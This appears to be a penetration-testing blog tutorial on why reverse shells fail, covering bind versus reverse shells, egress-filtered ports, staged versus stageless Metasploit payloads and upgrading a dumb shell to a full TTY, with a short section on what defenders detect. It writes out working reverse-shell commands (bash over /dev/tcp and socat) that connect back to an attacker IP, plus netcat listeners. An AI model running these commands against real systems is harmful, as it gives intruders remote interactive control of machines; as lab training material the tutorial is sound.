---
layout: post
title:  "Why your reverse shell dies"
description: "Bind versus reverse, blocked outbound ports, staged versus stageless payloads, and turning a dumb shell into a full interactive TTY."
date:   2025-06-24 09:00:00 +0000
categories: tutorials
tags: [shells, oscp]
---

A reverse shell that connects and then freezes, or never connects at all, or dies the moment you press Ctrl-C, is the most common half-hour of frustration in any lab. Almost every case comes down to four decisions: bind or reverse, which port, staged or stageless, and whether you upgraded the shell. Here is how to reason about each instead of trying random one-liners.

## Bind versus reverse: who dials whom

A **bind shell** opens a listener *on the target* and waits for you to connect in. A **reverse shell** makes the target connect *out* to a listener on your box. That single difference decides everything, because it decides which firewall is in the way.

```
  BIND SHELL                              REVERSE SHELL
  you ───connect──▶ target:4444          target ───connect──▶ you:4444
  blocked by the TARGET's                blocked by the TARGET's
  inbound firewall / NAT                 outbound (egress) firewall
```

Almost everything today sits behind NAT or an inbound firewall, so a bind shell's listening port is usually unreachable — which is why **reverse shells are the default**. You flip to a bind shell only when the target cannot make outbound connections but you *can* reach it inbound (a rare internal-pivot case). If your reverse shell will not connect, the target's *outbound* rules are the suspect; if your bind shell will not connect, the target's *inbound* rules are.

Set up the listener first, every time:

```
kali$ nc -lvnp 4444
```

Then trigger, from the target:

```
victim$ bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'
```

## Blocked outbound ports: pick a port that is allowed

A reverse shell to port 4444 fails constantly in real networks because egress is filtered — the host may only be allowed to talk out on 80, 443 and 53. You can watch this directly. With a firewall that permits only outbound 443, a shell to 4444 times out while the same shell to 443 connects instantly:

```
# listener on 4444 — nothing arrives, the callback is dropped
kali$ nc -lvnp 4444
(waits forever)

# listener on 443 — connects at once
kali$ nc -lvnp 443
Connection received on 10.10.14.20 43966
```

So **choose a port the target is allowed to use**. 443 is the best first guess: it is almost always open outbound and the traffic looks like HTTPS. 53 and 80 are good fallbacks. If you are not sure what egress is allowed, a quick way to find out is to listen on several common ports and have the target try each — whichever one calls back is your channel. This is the same filtering that stops [Chisel and Ligolo](/posts/pivoting-without-ssh-chisel-ligolo/) beacons, so a port that works for your shell works for your tunnel too.

## Staged versus stageless: why the Metasploit one does not fire

Metasploit payloads come in two shapes, and the naming is subtle:

- `windows/x64/meterpreter/reverse_tcp` — **staged**. The target first runs a tiny stub that connects back and *downloads* the rest of the payload over the same socket.
- `windows/x64/meterpreter_reverse_tcp` — **stageless**. The whole payload is self-contained in one blob.

The practical consequences:

- A **staged** payload needs the listener to *serve* the second stage, so it only works with a real handler (`exploit/multi/handler` with a matching `PAYLOAD`), never a bare `nc`. Point it at `nc` and it connects and dies, because nothing sends stage two.
- The stub and the handler must agree *exactly*. `reverse_tcp` to a `reverse_https` handler will not complete.
- **Stageless** payloads are bigger but need nothing downloaded, so they survive flaky links and work where the second stage would be blocked. When a staged payload "connects and drops", switch to stageless.

A bare `nc`/`bash` reverse shell is effectively stageless — there is no second stage — which is exactly why it is reliable for a first foothold.

## Upgrading to a full TTY

A raw `nc` shell is a "dumb" shell: no tab completion, no history, no `sudo` (it needs a terminal to prompt for a password), no `vim`, and — worst — pressing **Ctrl-C kills the whole shell** instead of the running command. Watch it refuse `sudo`:

```
victim$ tty
not a tty
victim$ sudo -l
sudo: a terminal is required to read the password
```

The full upgrade, step by step, which gets you a real PTY that survives Ctrl-C:

```
# 1. spawn a PTY on the target
victim$ python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. background the shell: press Ctrl-Z

# 3. on YOUR box, hand the raw terminal to the remote shell and resume it
kali$ stty raw -echo; fg

# 4. back in the shell, set a sane terminal and size
victim$ export TERM=xterm
victim$ stty rows 40 cols 120
```

After this, `tty` reports a real `/dev/pts/N`, `sudo` prompts correctly, and Ctrl-C interrupts the *command*, not the session:

```
victim$ tty
/dev/pts/2
victim$ sleep 30
^C                 # interrupts sleep, shell stays alive
victim$ echo survived ctrl-c
survived ctrl-c
```

A couple of notes. `stty rows/cols` should match your real terminal (`stty size` locally tells you) or full-screen tools like `vim` will draw garbage. If `python3` is absent, try `python`, `script -qc /bin/bash /dev/null`, or drop to `socat` on both ends for a PTY in one step:

```
kali$    socat file:`tty`,raw,echo=0 tcp-listen:4444
victim$  socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.5:4444
```

## The checklist, in order

1. **Reverse, not bind**, unless the target has no outbound path.
2. **Listener up before you trigger.** Half of all "it didn't connect" is this.
3. **Use an allowed outbound port** — 443 first, then 53 or 80.
4. **Staged needs a real handler**; use stageless (or plain `nc`/`bash`) when it drops.
5. **Upgrade to a PTY** so Ctrl-C, `sudo` and editors work.

Get those five right and the shell stops being the hard part, which frees you to focus on what you do next — enumeration and privilege escalation.

## What defenders see

Outbound connections from a server to an odd host, a shell interpreter (`bash`, `python`, `powershell`) spawning a network socket, and `/dev/tcp` usage in command lines are classic reverse-shell signals. Pushing shells onto 443 defeats naive port-based rules but not TLS inspection or egress allow-lists that only permit known destinations — which, as throughout this series, is the control that actually holds.
